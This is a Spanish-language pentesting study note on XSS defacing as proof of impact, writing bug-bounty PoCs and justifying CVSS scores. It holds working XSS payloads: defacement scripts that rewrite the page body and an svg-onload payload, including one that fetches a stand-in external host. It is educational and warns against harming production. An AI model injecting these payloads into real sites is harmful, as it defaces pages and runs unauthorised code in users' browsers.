---
tags:
  - Web/Red-Team
  - Pentesting/Reporting
  - XSS
Descripción: "El defacing como prueba visual del primitivo, y lo que de verdad importa alrededor: construir una PoC reproducible y argumentar la severidad"
Fecha de actualización: 2026-12-11
Nota previa: "[[08 - Herramientas para XSS]]"
Nota siguiente: "[[10 - Phishing]]"
Area: "[[XSS.base|XSS]]"
---
El ataque más simple sobre un [[01 - XSS Almacenado|XSS almacenado]] es el `defacing`: <mark style="background: #ADCCFFA6;">alterar el aspecto de la página para todo el que la visite</mark>. Es la firma clásica de los grupos hacktivistas, pero como *ataque* tiene poco interés — no roba nada ni escala a ningún sitio.

Su valor real es otro, y es el motivo por el que esta nota existe: <mark style="background: #FFB86CA6;">el defacing es la demostración visual más contundente del primitivo</mark>. Una captura de la página alterada prueba, sin que nadie tenga que entender JavaScript, que puedes ejecutar código arbitrario en el navegador de **todos** los usuarios. Eso lo convierte en una herramienta de comunicación, y comunicar el impacto es la mitad del trabajo de un hallazgo.

# Los primitivos de alteración del DOM

Con ejecución de JavaScript, cuatro propiedades cubren casi cualquier alteración visible:

| Elemento | Propiedad |
| - | - |
| Color de fondo | `document.body.style.background` |
| Imagen de fondo | `document.body.style.backgroundImage` |
| Título de la pestaña | `document.title` |
| Contenido de la página | `element.innerHTML` |

```html
<script>document.body.style.background = "#141d2b"</script>
<script>document.title = 'Comprometido'</script>
```

Para reemplazar el contenido entero, lo habitual es sobrescribir el `body`. Conviene preparar el HTML aparte, probarlo en local y minificarlo a una línea:

```html
<script>document.body.innerHTML = '<center><h1 style="color:#fff">PoC - XSS almacenado</h1><p>Origen: '+window.origin+'</p></center>'</script>
```

<mark style="background: #FFB8EBA6;">Incluir `window.origin` en el propio defacing es un detalle que mejora la evidencia</mark>: la captura muestra a la vez la alteración y el origen exacto donde ejecutó, que es [[00 - Introducción a XSS|lo que determina el impacto]]. Dos pruebas en una imagen.

Un apunte sobre el orden de ejecución: en el código fuente el contenido original sigue ahí y tu payload aparece donde lo inyectaste. Si la inyección está a mitad del documento, los scripts legítimos que vienen **después** pueden sobrescribir tu cambio al ejecutarse. Envolver el payload en un listener evita la carrera:

```html
<script>addEventListener('DOMContentLoaded',()=>{document.body.innerHTML='...'})</script>
```

> [!danger]+ No desfigures nada en producción
> Esto es una técnica para un lab, para un entorno de staging o para una PoC acordada por escrito. <mark style="background: #FF5582A6;">Alterar la interfaz de un sitio en producción afecta a usuarios reales, puede constituir daño y, en un programa de bug bounty, es causa habitual de descalificación</mark> incluso cuando la vulnerabilidad es legítima. Si el XSS es **almacenado**, el defacing queda ahí hasta que alguien lo borre: estarías dejando una página desfigurada para clientes de verdad.
>
> La forma correcta de demostrar el mismo primitivo sin daño: un cambio **que solo tú ves** (un `console.log`, un `document.title` en tu propia sesión) o la alteración sobre tu propio perfil/recurso, no sobre una página compartida.

# Lo que de verdad decide si te pagan: la PoC

Un XSS confirmado y mal documentado se cierra como *informational*. Una PoC bien construida reúne cinco propiedades:

1. <mark style="background: #ADCCFFA6;">**Reproducible desde cero**</mark>. Una URL completa o una secuencia numerada de pasos que funcione en una ventana limpia, sin estado previo. Si hace falta estar logueado, dilo e indica con qué rol.
2. **Mínima.** Un payload que hace una cosa. Nada de polyglots de 300 caracteres: el triador tiene que entenderlo de un vistazo y verificarlo en treinta segundos.
3. **Inofensiva.** `alert(document.domain)` o un `fetch` a tu colaborador. Nunca un payload que exfiltre datos de terceros, altere nada ni moleste a usuarios reales.
4. **Con el origen visible.** `alert(document.domain)` en lugar de `alert(1)`: la captura prueba *dónde* ejecuta. Es lo que distingue un XSS en el dominio principal de uno en un sandbox de terceros irrelevante.
5. **Con la petición cruda.** Adjunta la petición HTTP completa (de Burp/Caido), no solo una descripción. Elimina de ella tus cookies antes de enviarla.

> [!important]+ El payload de PoC canónico
> ```html
> "><svg onload="alert(document.domain)">
> ```
> <mark style="background: #8000E1A6;">`document.domain` y no `1`, `svg onload` y no `script` (funciona también en sinks de `innerHTML`), y el `">` delante para que sirva tanto en cuerpo como tras un atributo</mark>. Para blind o para contextos sin interfaz, el equivalente con callback: `"><svg onload="fetch('//x.yz/?d='+document.domain)">`.

# Argumentar la severidad

La puntuación no es un trámite: es lo que determina el pago y la prioridad de arreglo. Para XSS, el vector CVSS 3.1 de referencia de un **reflejado** es:

```text
CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N   →   6.1 (Medium)
```

Las métricas que de verdad mueven ese número, y cómo se justifica cada una:

| Métrica | Cuándo cambia | Efecto |
| - | - | - |
| `UI:R` → `UI:N` | El XSS es **almacenado**, o el reflejado se sirve vía [[01 - Introducción a Web Cache Poisoning\|caché envenenada]] | <mark style="background: #FFB86CA6;">Sube claramente: desaparece el requisito de interacción</mark> |
| `PR:N` → `PR:L` | Hace falta una cuenta para inyectar | Baja |
| `S:C` | Casi siempre aplica en XSS: se compromete un componente (el navegador) distinto del vulnerable | Mantener `S:C` es correcto y a menudo lo discuten |
| `C:L`/`I:L` → `C:H`/`I:H` | Demuestras lectura de datos sensibles o **account takeover** completo | <mark style="background: #FF5582A6;">El salto grande</mark> |

<mark style="background: #ADCCFFA6;">El argumento que más mueve la aguja no es el payload, sino la cadena</mark>. "Hay XSS" es `medium`. "Hay XSS, y con él cambio el email de recuperación de la víctima y tomo su cuenta" —con la petición que lo hace— es `high`/`critical`. Es exactamente el trabajo de [[00 - Introducción a la explotación XSS avanzada|la explotación avanzada]]: pasar del `alert` a una acción con consecuencia de negocio.

> [!important]+ Documenta el contexto, no solo el bug
> Tres datos que casi nadie incluye y que suben la valoración porque hacen el trabajo del triador:
> - **Quién es la víctima realista.** "Cualquier visitante del perfil público" o "el administrador que revisa solicitudes pendientes" no valen lo mismo.
> - **Si hay CSP y por qué no mitiga.** Si has saltado la política, dilo: has derrotado un control de seguridad, y eso es parte del hallazgo.
> - **Si el payload se autorreplica.** Si desde la sesión de la víctima puedes volver a inyectar en el mismo campo almacenable, es un gusano. Dilo explícitamente.

# El defacing en un red team

En un ejercicio de red team o en una presentación a dirección, el defacing sí tiene uso propio: es la única demostración de impacto que un comité no técnico entiende sin explicación. <mark style="background: #8000E1A6;">Una captura de la web corporativa alterada comunica en un segundo lo que tres páginas de informe técnico no consiguen</mark>. Con dos condiciones: que esté autorizado por escrito y que se haga sobre un entorno controlado o con reversión inmediata.

El primer ataque con impacto real sobre el usuario es inyectar un formulario falso en una página legítima: [[10 - Phishing]].

> [!info]+ Fuentes de referencia
> - [FIRST — CVSS v3.1 Specification y calculadora](https://www.first.org/cvss/calculator/3.1) — para justificar el vector, no para improvisarlo.
> - [PortSwigger — Exploiting XSS](https://portswigger.net/web-security/cross-site-scripting/exploiting)
> - [HackerOne — Writing good reports](https://docs.hackerone.com/en/articles/8369826-submitting-reports) — qué espera un triador en una PoC.
